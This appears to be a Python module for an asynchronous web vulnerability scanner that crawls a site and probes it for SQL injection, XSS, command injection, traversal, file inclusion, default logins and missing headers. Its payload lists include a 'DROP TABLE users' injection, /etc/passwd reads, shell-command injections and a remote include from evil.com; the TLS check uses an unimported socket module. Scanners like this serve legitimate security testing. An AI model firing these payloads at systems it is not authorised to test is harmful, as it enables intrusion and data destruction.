"""
Web scanner module for web application vulnerability detection
"""

import asyncio
import logging
import re
import time
from typing import Dict, List, Optional, Any
from dataclasses import dataclass
from urllib.parse import urljoin, urlparse, parse_qs

import aiohttp
import requests
from bs4 import BeautifulSoup

from utils.config import Config


@dataclass
class WebVulnerability:
    """Data class for web vulnerability information"""
    url: str
    vulnerability_type: str
    parameter: Optional[str]
    payload: Optional[str]
    evidence: str
    severity: str
    description: str
    recommendation: str


class WebScanner:
    """Web application vulnerability scanner"""
    
    def __init__(self, config: Config):
        """Initialize the web scanner"""
        self.config = config
        self.logger = logging.getLogger(__name__)
        self.session = None
        
        # Common vulnerability payloads
        self.sql_payloads = [
            "'", "''", "\"", "\\\"", "\\", "\\\\", 
            "1' OR '1'='1", "1\" OR \"1\"=\"1", 
            "' OR 1=1--", "\" OR 1=1--",
            "'; DROP TABLE users--", "'; INSERT INTO users VALUES('hacker','pass')--"
        ]
        
        self.xss_payloads = [
            "<script>alert('XSS')</script>",
            "<img src=x onerror=alert('XSS')>",
            "javascript:alert('XSS')",
            "';alert('XSS');//",
            "\";alert('XSS');//",
            "<svg onload=alert('XSS')>"
        ]
        
        self.command_payloads = [
            "; ls", "; dir", "| whoami", "& whoami",
            "; cat /etc/passwd", "| cat /etc/passwd",
            "`id`", "$(id)", ";id"
        ]
    
    async def __aenter__(self):
        """Async context manager entry"""
        self.session = aiohttp.ClientSession(
            timeout=aiohttp.ClientTimeout(total=self.config.scan_timeout),
            headers={'User-Agent': 'Mozilla/5.0 (compatible; SecurityScanner/1.0)'}
        )
        return self
    
    async def __aexit__(self, exc_type, exc_val, exc_tb):
        """Async context manager exit"""
        if self.session:
            await self.session.close()
    
    async def scan_web_application(self, target: str) -> List[Dict[str, Any]]:
        """Perform comprehensive web application security scan"""
        vulnerabilities = []
        
        try:
            # Normalize target URL
            base_url = self._normalize_url(target)
            
            # Discover pages and forms
            pages = await self._discover_pages(base_url)
            forms = await self._discover_forms(base_url, pages)
            
            # Scan for various vulnerability types
            scan_tasks = [
                self._scan_sql_injection(base_url, pages, forms),
                self._scan_xss(base_url, pages, forms),
                self._scan_command_injection(base_url, pages, forms),
                self._scan_directory_traversal(base_url),
                self._scan_file_inclusion(base_url),
                self._scan_authentication_bypass(base_url),
                self._scan_information_disclosure(base_url),
                self._scan_csrf(base_url, forms),
                self._scan_security_headers(base_url),
                self._scan_ssl_tls(base_url)
            ]
            
            results = await asyncio.gather(*scan_tasks, return_exceptions=True)
            
            for result in results:
                if isinstance(result, list):
                    vulnerabilities.extend(result)
                elif isinstance(result, Exception):
                    self.logger.error(f"Error in web scan: {str(result)}")
            
            # Remove duplicates and prioritize
            vulnerabilities = self._deduplicate_web_vulnerabilities(vulnerabilities)
            
        except Exception as e:
            self.logger.error(f"Error scanning web application {target}: {str(e)}")
        
        return vulnerabilities
    
    async def _discover_pages(self, base_url: str) -> List[str]:
        """Discover pages in the web application"""
        pages = set([base_url])
        
        try:
            async with self.session.get(base_url, ssl=False) as response:
                if response.status == 200:
                    html = await response.text()
                    soup = BeautifulSoup(html, 'html.parser')
                    
                    # Extract all links
                    for link in soup.find_all('a', href=True):
                        href = link['href']
                        full_url = urljoin(base_url, href)
                        
                        # Only include same-origin links
                        if urlparse(full_url).netloc == urlparse(base_url).netloc:
                            pages.add(full_url)
            
            # Common directory/file discovery
            common_paths = [
                '/admin', '/login', '/dashboard', '/api', '/upload',
                '/backup', '/config', '/test', '/dev', '/staging',
                '/robots.txt', '/sitemap.xml', '/.git/config',
                '/phpinfo.php', '/info.php', '/test.php'
            ]
            
            for path in common_paths:
                test_url = urljoin(base_url, path)
                try:
                    async with self.session.get(test_url, ssl=False) as response:
                        if response.status in [200, 301, 302, 403]:
                            pages.add(test_url)
                except:
                    continue
                    
        except Exception as e:
            self.logger.error(f"Error discovering pages: {str(e)}")
        
        return list(pages)
    
    async def _discover_forms(self, base_url: str, pages: List[str]) -> List[Dict[str, Any]]:
        """Discover forms in the web application"""
        forms = []
        
        try:
            for page in pages:
                try:
                    async with self.session.get(page, ssl=False) as response:
                        if response.status == 200:
                            html = await response.text()
                            soup = BeautifulSoup(html, 'html.parser')
                            
                            for form in soup.find_all('form'):
                                form_data = {
                                    'url': urljoin(base_url, form.get('action', page)),
                                    'method': form.get('method', 'GET').upper(),
                                    'inputs': []
                                }
                                
                                for input_tag in form.find_all(['input', 'textarea', 'select']):
                                    input_data = {
                                        'name': input_tag.get('name', ''),
                                        'type': input_tag.get('type', 'text'),
                                        'value': input_tag.get('value', '')
                                    }
                                    form_data['inputs'].append(input_data)
                                
                                forms.append(form_data)
                                
                except Exception:
                    continue
                    
        except Exception as e:
            self.logger.error(f"Error discovering forms: {str(e)}")
        
        return forms
    
    async def _scan_sql_injection(self, base_url: str, pages: List[str], forms: List[Dict[str, Any]]) -> List[Dict[str, Any]]:
        """Scan for SQL injection vulnerabilities"""
        vulnerabilities = []
        
        try:
            # Test URL parameters
            for page in pages:
                parsed = urlparse(page)
                if parsed.query:
                    params = parse_qs(parsed.query)
                    for param_name in params.keys():
                        for payload in self.sql_payloads:
                            test_params = params.copy()
                            test_params[param_name] = [payload]
                            
                            test_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}?" + \
                                      '&'.join([f"{k}={v[0]}" for k, v in test_params.items()])
                            
                            if await self._test_sql_injection(test_url, payload):
                                vulnerabilities.append({
                                    "id": f"sqli_url_{param_name}_{hash(page) % 10000}",
                                    "name": "SQL Injection",
                                    "description": f"SQL injection vulnerability in URL parameter '{param_name}'",
                                    "severity": "critical",
                                    "cvss_score": 9.8,
                                    "url": page,
                                    "parameter": param_name,
                                    "payload": payload,
                                    "protocol": "http"
                                })
                                break
            
            # Test form inputs
            for form in forms:
                for input_field in form['inputs']:
                    if input_field['name']:
                        for payload in self.sql_payloads:
                            test_data = {}
                            for inp in form['inputs']:
                                test_data[inp['name']] = payload if inp['name'] == input_field['name'] else inp['value']
                            
                            if await self._test_form_sql_injection(form, test_data, payload):
                                vulnerabilities.append({
                                    "id": f"sqli_form_{input_field['name']}_{hash(form['url']) % 10000}",
                                    "name": "SQL Injection",
                                    "description": f"SQL injection vulnerability in form field '{input_field['name']}'",
                                    "severity": "critical",
                                    "cvss_score": 9.8,
                                    "url": form['url'],
                                    "parameter": input_field['name'],
                                    "payload": payload,
                                    "protocol": "http"
                                })
                                break
                                
        except Exception as e:
            self.logger.error(f"Error scanning SQL injection: {str(e)}")
        
        return vulnerabilities
    
    async def _scan_xss(self, base_url: str, pages: List[str], forms: List[Dict[str, Any]]) -> List[Dict[str, Any]]:
        """Scan for Cross-Site Scripting vulnerabilities"""
        vulnerabilities = []
        
        try:
            # Test URL parameters
            for page in pages:
                parsed = urlparse(page)
                if parsed.query:
                    params = parse_qs(parsed.query)
                    for param_name in params.keys():
                        for payload in self.xss_payloads:
                            test_params = params.copy()
                            test_params[param_name] = [payload]
                            
                            test_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}?" + \
                                      '&'.join([f"{k}={v[0]}" for k, v in test_params.items()])
                            
                            if await self._test_xss(test_url, payload):
                                vulnerabilities.append({
                                    "id": f"xss_url_{param_name}_{hash(page) % 10000}",
                                    "name": "Cross-Site Scripting (XSS)",
                                    "description": f"XSS vulnerability in URL parameter '{param_name}'",
                                    "severity": "high",
                                    "cvss_score": 7.5,
                                    "url": page,
                                    "parameter": param_name,
                                    "payload": payload,
                                    "protocol": "http"
                                })
                                break
            
            # Test form inputs
            for form in forms:
                for input_field in form['inputs']:
                    if input_field['name'] and input_field['type'] not in ['hidden', 'submit', 'button']:
                        for payload in self.xss_payloads:
                            test_data = {}
                            for inp in form['inputs']:
                                test_data[inp['name']] = payload if inp['name'] == input_field['name'] else inp['value']
                            
                            if await self._test_form_xss(form, test_data, payload):
                                vulnerabilities.append({
                                    "id": f"xss_form_{input_field['name']}_{hash(form['url']) % 10000}",
                                    "name": "Cross-Site Scripting (XSS)",
                                    "description": f"XSS vulnerability in form field '{input_field['name']}'",
                                    "severity": "high",
                                    "cvss_score": 7.5,
                                    "url": form['url'],
                                    "parameter": input_field['name'],
                                    "payload": payload,
                                    "protocol": "http"
                                })
                                break
                                
        except Exception as e:
            self.logger.error(f"Error scanning XSS: {str(e)}")
        
        return vulnerabilities
    
    async def _scan_command_injection(self, base_url: str, pages: List[str], forms: List[Dict[str, Any]]) -> List[Dict[str, Any]]:
        """Scan for command injection vulnerabilities"""
        vulnerabilities = []
        
        try:
            # Test URL parameters
            for page in pages:
                parsed = urlparse(page)
                if parsed.query:
                    params = parse_qs(parsed.query)
                    for param_name in params.keys():
                        for payload in self.command_payloads:
                            test_params = params.copy()
                            test_params[param_name] = [payload]
                            
                            test_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}?" + \
                                      '&'.join([f"{k}={v[0]}" for k, v in test_params.items()])
                            
                            if await self._test_command_injection(test_url, payload):
                                vulnerabilities.append({
                                    "id": f"cmd_url_{param_name}_{hash(page) % 10000}",
                                    "name": "Command Injection",
                                    "description": f"Command injection vulnerability in URL parameter '{param_name}'",
                                    "severity": "critical",
                                    "cvss_score": 9.8,
                                    "url": page,
                                    "parameter": param_name,
                                    "payload": payload,
                                    "protocol": "http"
                                })
                                break
            
            # Test form inputs
            for form in forms:
                for input_field in form['inputs']:
                    if input_field['name']:
                        for payload in self.command_payloads:
                            test_data = {}
                            for inp in form['inputs']:
                                test_data[inp['name']] = payload if inp['name'] == input_field['name'] else inp['value']
                            
                            if await self._test_form_command_injection(form, test_data, payload):
                                vulnerabilities.append({
                                    "id": f"cmd_form_{input_field['name']}_{hash(form['url']) % 10000}",
                                    "name": "Command Injection",
                                    "description": f"Command injection vulnerability in form field '{input_field['name']}'",
                                    "severity": "critical",
                                    "cvss_score": 9.8,
                                    "url": form['url'],
                                    "parameter": input_field['name'],
                                    "payload": payload,
                                    "protocol": "http"
                                })
                                break
                                
        except Exception as e:
            self.logger.error(f"Error scanning command injection: {str(e)}")
        
        return vulnerabilities
    
    async def _scan_directory_traversal(self, base_url: str) -> List[Dict[str, Any]]:
        """Scan for directory traversal vulnerabilities"""
        vulnerabilities = []
        
        try:
            traversal_payloads = [
                "../../../etc/passwd",
                "..\\..\\..\\windows\\system32\\drivers\\etc\\hosts",
                "....//....//....//etc/passwd",
                "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
                "..%252f..%252f..%252fetc%252fpasswd"
            ]
            
            for payload in traversal_payloads:
                test_url = f"{base_url}?file={payload}"
                
                if await self._test_directory_traversal(test_url):
                    vulnerabilities.append({
                        "id": f"dir_trav_{hash(base_url) % 10000}",
                        "name": "Directory Traversal",
                        "description": "Directory traversal vulnerability allows access to system files",
                        "severity": "high",
                        "cvss_score": 7.5,
                        "url": test_url,
                        "payload": payload,
                        "protocol": "http"
                    })
                    break
                    
        except Exception as e:
            self.logger.error(f"Error scanning directory traversal: {str(e)}")
        
        return vulnerabilities
    
    async def _scan_file_inclusion(self, base_url: str) -> List[Dict[str, Any]]:
        """Scan for file inclusion vulnerabilities"""
        vulnerabilities = []
        
        try:
            inclusion_payloads = [
                "http://evil.com/shell.txt",
                "php://filter/read=convert.base64-encode/resource=index.php",
                "data://text/plain;base64,PD9waHAgcGhwaW5mbygpOyA/Pg==",
                "expect://id"
            ]
            
            for payload in inclusion_payloads:
                test_url = f"{base_url}?page={payload}"
                
                if await self._test_file_inclusion(test_url):
                    vulnerabilities.append({
                        "id": f"file_inc_{hash(base_url) % 10000}",
                        "name": "File Inclusion",
                        "description": "File inclusion vulnerability allows inclusion of remote/local files",
                        "severity": "high",
                        "cvss_score": 8.6,
                        "url": test_url,
                        "payload": payload,
                        "protocol": "http"
                    })
                    break
                    
        except Exception as e:
            self.logger.error(f"Error scanning file inclusion: {str(e)}")
        
        return vulnerabilities
    
    async def _scan_authentication_bypass(self, base_url: str) -> List[Dict[str, Any]]:
        """Scan for authentication bypass vulnerabilities"""
        vulnerabilities = []
        
        try:
            # Test common admin paths
            admin_paths = [
                '/admin', '/administrator', '/admin.php', '/admin.html',
                '/login', '/login.php', '/wp-admin', '/wp-login.php'
            ]
            
            for path in admin_paths:
                test_url = urljoin(base_url, path)
                
                # Test for default credentials
                default_creds = [
                    ('admin', 'admin'),
                    ('admin', 'password'),
                    ('admin', '123456'),
                    ('root', 'root'),
                    ('test', 'test')
                ]
                
                for username, password in default_creds:
                    if await self._test_authentication(test_url, username, password):
                        vulnerabilities.append({
                            "id": f"auth_bypass_{path.replace('/', '_')}_{hash(base_url) % 10000}",
                            "name": "Weak Authentication",
                            "description": f"Weak or default credentials found on {path}",
                            "severity": "high",
                            "cvss_score": 8.1,
                            "url": test_url,
                            "protocol": "http"
                        })
                        break
                        
        except Exception as e:
            self.logger.error(f"Error scanning authentication bypass: {str(e)}")
        
        return vulnerabilities
    
    async def _scan_information_disclosure(self, base_url: str) -> List[Dict[str, Any]]:
        """Scan for information disclosure vulnerabilities"""
        vulnerabilities = []
        
        try:
            # Test for sensitive files
            sensitive_files = [
                '/.git/config', '/.env', '/config.php', '/database.yml',
                '/web.config', '/.htaccess', '/backup.sql', '/dump.sql',
                '/phpinfo.php', '/info.php', '/test.php'
            ]
            
            for file_path in sensitive_files:
                test_url = urljoin(base_url, file_path)
                
                try:
                    async with self.session.get(test_url, ssl=False) as response:
                        if response.status == 200:
                            content = await response.text()
                            
                            # Check if content contains sensitive information
                            if any(keyword in content.lower() for keyword in ['password', 'secret', 'key', 'token']):
                                vulnerabilities.append({
                                    "id": f"info_disc_{file_path.replace('/', '_')}_{hash(base_url) % 10000}",
                                    "name": "Information Disclosure",
                                    "description": f"Sensitive information exposed in {file_path}",
                                    "severity": "medium",
                                    "cvss_score": 5.3,
                                    "url": test_url,
                                    "protocol": "http"
                                })
                                
                except:
                    continue
                    
        except Exception as e:
            self.logger.error(f"Error scanning information disclosure: {str(e)}")
        
        return vulnerabilities
    
    async def _scan_csrf(self, base_url: str, forms: List[Dict[str, Any]]) -> List[Dict[str, Any]]:
        """Scan for CSRF vulnerabilities"""
        vulnerabilities = []
        
        try:
            for form in forms:
                # Check for CSRF token
                has_csrf_token = False
                
                # Look for common CSRF token field names
                csrf_fields = ['csrf_token', 'csrfmiddlewaretoken', '_token', 'authenticity_token']
                
                for input_field in form['inputs']:
                    if input_field['name'] in csrf_fields:
                        has_csrf_token = True
                        break
                
                # Check for CSRF token in meta tags (would need to parse HTML)
                # For simplicity, we'll just check form fields
                
                if not has_csrf_token and form['method'] == 'POST':
                    vulnerabilities.append({
                        "id": f"csrf_{hash(form['url']) % 10000}",
                        "name": "Cross-Site Request Forgery (CSRF)",
                        "description": f"Form missing CSRF protection token",
                        "severity": "medium",
                        "cvss_score": 6.5,
                        "url": form['url'],
                        "protocol": "http"
                    })
                    
        except Exception as e:
            self.logger.error(f"Error scanning CSRF: {str(e)}")
        
        return vulnerabilities
    
    async def _scan_security_headers(self, base_url: str) -> List[Dict[str, Any]]:
        """Scan for missing security headers"""
        vulnerabilities = []
        
        try:
            async with self.session.get(base_url, ssl=False) as response:
                headers = response.headers
                
                # Check for important security headers
                security_headers = {
                    'X-Frame-Options': 'Clickjacking protection',
                    'X-Content-Type-Options': 'MIME type sniffing protection',
                    'X-XSS-Protection': 'XSS filtering',
                    'Strict-Transport-Security': 'HTTPS enforcement',
                    'Content-Security-Policy': 'Content injection protection',
                    'Referrer-Policy': 'Referrer information control'
                }
                
                missing_headers = []
                for header, description in security_headers.items():
                    if header not in headers:
                        missing_headers.append(header)
                
                if missing_headers:
                    vulnerabilities.append({
                        "id": f"missing_headers_{hash(base_url) % 10000}",
                        "name": "Missing Security Headers",
                        "description": f"Missing security headers: {', '.join(missing_headers)}",
                        "severity": "low",
                        "cvss_score": 3.7,
                        "url": base_url,
                        "protocol": "http"
                    })
                    
        except Exception as e:
            self.logger.error(f"Error scanning security headers: {str(e)}")
        
        return vulnerabilities
    
    async def _scan_ssl_tls(self, base_url: str) -> List[Dict[str, Any]]:
        """Scan for SSL/TLS vulnerabilities"""
        vulnerabilities = []
        
        try:
            parsed = urlparse(base_url)
            if parsed.scheme == 'https':
                # Check SSL/TLS configuration
                import ssl
                
                context = ssl.create_default_context()
                context.check_hostname = False
                context.verify_mode = ssl.CERT_NONE
                
                with socket.create_connection((parsed.hostname, parsed.port or 443), timeout=10) as sock:
                    with context.wrap_socket(sock, server_hostname=parsed.hostname) as ssock:
                        cert = ssock.getpeercert()
                        cipher = ssock.cipher()
                        
                        # Check for weak ciphers
                        if cipher and any(weak in cipher[0].lower() for weak in ['rc4', 'des', '3des']):
                            vulnerabilities.append({
                                "id": f"weak_cipher_{hash(base_url) % 10000}",
                                "name": "Weak SSL/TLS Cipher",
                                "description": f"Weak cipher suite in use: {cipher[0]}",
                                "severity": "medium",
                                "cvss_score": 5.3,
                                "url": base_url,
                                "protocol": "https"
                            })
                        
                        # Check for SSLv2/SSLv3
                        if cipher and 'ssl' in cipher[1].lower() and any(version in cipher[1].lower() for version in ['ssl2', 'ssl3']):
                            vulnerabilities.append({
                                "id": f"old_ssl_{hash(base_url) % 10000}",
                                "name": "Outdated SSL/TLS Version",
                                "description": f"Outdated SSL/TLS version in use: {cipher[1]}",
                                "severity": "high",
                                "cvss_score": 7.5,
                                "url": base_url,
                                "protocol": "https"
                            })
                            
        except Exception as e:
            self.logger.debug(f"Error scanning SSL/TLS: {str(e)}")
        
        return vulnerabilities
    
    async def _test_sql_injection(self, url: str, payload: str) -> bool:
        """Test for SQL injection vulnerability"""
        try:
            async with self.session.get(url, ssl=False) as response:
                content = await response.text()
                
                # Check for SQL error messages
                sql_errors = [
                    "SQL syntax", "mysql_fetch", "ORA-", "Microsoft OLE DB",
                    "ODBC SQL Server Driver", "SQLiteException", "PostgreSQL query failed"
                ]
                
                return any(error in content for error in sql_errors)
                
        except Exception:
            return False
    
    async def _test_form_sql_injection(self, form: Dict[str, Any], data: Dict[str, str], payload: str) -> bool:
        """Test form for SQL injection vulnerability"""
        try:
            if form['method'] == 'GET':
                async with self.session.get(form['url'], params=data, ssl=False) as response:
                    content = await response.text()
            else:
                async with self.session.post(form['url'], data=data, ssl=False) as response:
                    content = await response.text()
            
            # Check for SQL error messages
            sql_errors = [
                "SQL syntax", "mysql_fetch", "ORA-", "Microsoft OLE DB",
                "ODBC SQL Server Driver", "SQLiteException", "PostgreSQL query failed"
            ]
            
            return any(error in content for error in sql_errors)
            
        except Exception:
            return False
    
    async def _test_xss(self, url: str, payload: str) -> bool:
        """Test for XSS vulnerability"""
        try:
            async with self.session.get(url, ssl=False) as response:
                content = await response.text()
                
                # Check if payload is reflected in response
                return payload.replace('<script>', '').replace('</script>', '').replace('alert(', '').replace(')', '') in content
                
        except Exception:
            return False
    
    async def _test_form_xss(self, form: Dict[str, Any], data: Dict[str, str], payload: str) -> bool:
        """Test form for XSS vulnerability"""
        try:
            if form['method'] == 'GET':
                async with self.session.get(form['url'], params=data, ssl=False) as response:
                    content = await response.text()
            else:
                async with self.session.post(form['url'], data=data, ssl=False) as response:
                    content = await response.text()
            
            # Check if payload is reflected in response
            return payload.replace('<script>', '').replace('</script>', '').replace('alert(', '').replace(')', '') in content
            
        except Exception:
            return False
    
    async def _test_command_injection(self, url: str, payload: str) -> bool:
        """Test for command injection vulnerability"""
        try:
            async with self.session.get(url, ssl=False) as response:
                content = await response.text()
                
                # Check for command output indicators
                command_indicators = [
                    "uid=", "gid=", "root:", "bin/bash", "system32",
                    "Directory of", "Volume Serial Number"
                ]
                
                return any(indicator in content for indicator in command_indicators)
                
        except Exception:
            return False
    
    async def _test_form_command_injection(self, form: Dict[str, Any], data: Dict[str, str], payload: str) -> bool:
        """Test form for command injection vulnerability"""
        try:
            if form['method'] == 'GET':
                async with self.session.get(form['url'], params=data, ssl=False) as response:
                    content = await response.text()
            else:
                async with self.session.post(form['url'], data=data, ssl=False) as response:
                    content = await response.text()
            
            # Check for command output indicators
            command_indicators = [
                "uid=", "gid=", "root:", "bin/bash", "system32",
                "Directory of", "Volume Serial Number"
            ]
            
            return any(indicator in content for indicator in command_indicators)
            
        except Exception:
            return False
    
    async def _test_directory_traversal(self, url: str) -> bool:
        """Test for directory traversal vulnerability"""
        try:
            async with self.session.get(url, ssl=False) as response:
                content = await response.text()
                
                # Check for file content indicators
                file_indicators = [
                    "root:x:0:0", "bin/bash", "# This is the hosts file",
                    "[boot loader]", "default=multi"
                ]
                
                return any(indicator in content for indicator in file_indicators)
                
        except Exception:
            return False
    
    async def _test_file_inclusion(self, url: str) -> bool:
        """Test for file inclusion vulnerability"""
        try:
            async with self.session.get(url, ssl=False) as response:
                content = await response.text()
                
                # Check for inclusion indicators
                inclusion_indicators = [
                    "<?php", "phpinfo()", "system(", "shell_exec(",
                    "uid=", "gid=", "root:"
                ]
                
                return any(indicator in content for indicator in inclusion_indicators)
                
        except Exception:
            return False
    
    async def _test_authentication(self, url: str, username: str, password: str) -> bool:
        """Test authentication with credentials"""
        try:
            # This would need to be customized based on the login form structure
            # For now, just try basic HTTP auth
            auth = aiohttp.BasicAuth(username, password)
            
            async with self.session.get(url, auth=auth, ssl=False) as response:
                return response.status not in [401, 403]
                
        except Exception:
            return False
    
    def _normalize_url(self, target: str) -> str:
        """Normalize target URL"""
        if not target.startswith(('http://', 'https://')):
            target = f'http://{target}'
        return target
    
    def _deduplicate_web_vulnerabilities(self, vulnerabilities: List[Dict[str, Any]]) -> List[Dict[str, Any]]:
        """Remove duplicate web vulnerabilities"""
        seen = set()
        unique_vulns = []
        
        for vuln in vulnerabilities:
            # Create unique key based on URL, vulnerability type, and parameter
            key = (vuln.get('url'), vuln.get('name'), vuln.get('parameter'))
            if key not in seen:
                seen.add(key)
                unique_vulns.append(vuln)
        
        return unique_vulns
